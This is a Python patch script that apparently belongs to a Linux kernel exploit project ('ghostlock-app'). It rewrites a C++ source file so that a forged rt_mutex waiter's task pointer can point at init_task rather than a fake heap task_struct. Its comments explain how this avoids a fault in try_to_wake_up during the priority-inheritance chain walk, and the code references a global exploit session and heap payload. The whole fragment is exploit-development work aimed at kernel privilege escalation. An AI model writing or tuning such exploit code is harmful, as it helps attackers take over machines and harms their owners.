p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "                {8, (std::getenv(\"GLK_POISON\") != nullptr",
])
assert old in s, "task word missing"

new = nl.join([
    "                /* GLK_TASK_INIT points waiter->task at init_task.  With the",
    "                 * !child arm the waiters root stays empty, so the follow-up",
    "                 * rt_mutex_enqueue() makes our node the cached leftmost and the",
    "                 * chain wakes rt_mutex_top_waiter(lock)->task at [9].  A payload",
    "                 * page there is not a task_struct and faults; init_task is real",
    "                 * and TASK_RUNNING, so try_to_wake_up() returns immediately. */",
    "                {8, (std::getenv(\"GLK_TASK_INIT\") != nullptr",
    "                         ? clean_alias(0x036f4980ULL)",
    "                         : (std::getenv(\"GLK_POISON\") != nullptr",
])
s = s.replace(old, new, 1)

# close the extra parenthesis of the nested conditional
old2 = nl.join([
    "                         : static_cast<uint64_t>(",
    "                                   session::g_exploit_session.heap.current.fake_task)),",
    "                 \"task\"},",
])
assert old2 in s, "task tail missing"
new2 = nl.join([
    "                                   : static_cast<uint64_t>(",
    "                                             session::g_exploit_session.heap.current",
    "                                                       .fake_task))),",
    "                 \"task\"},",
])
s = s.replace(old2, new2, 1)

open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_TASK_INIT added")
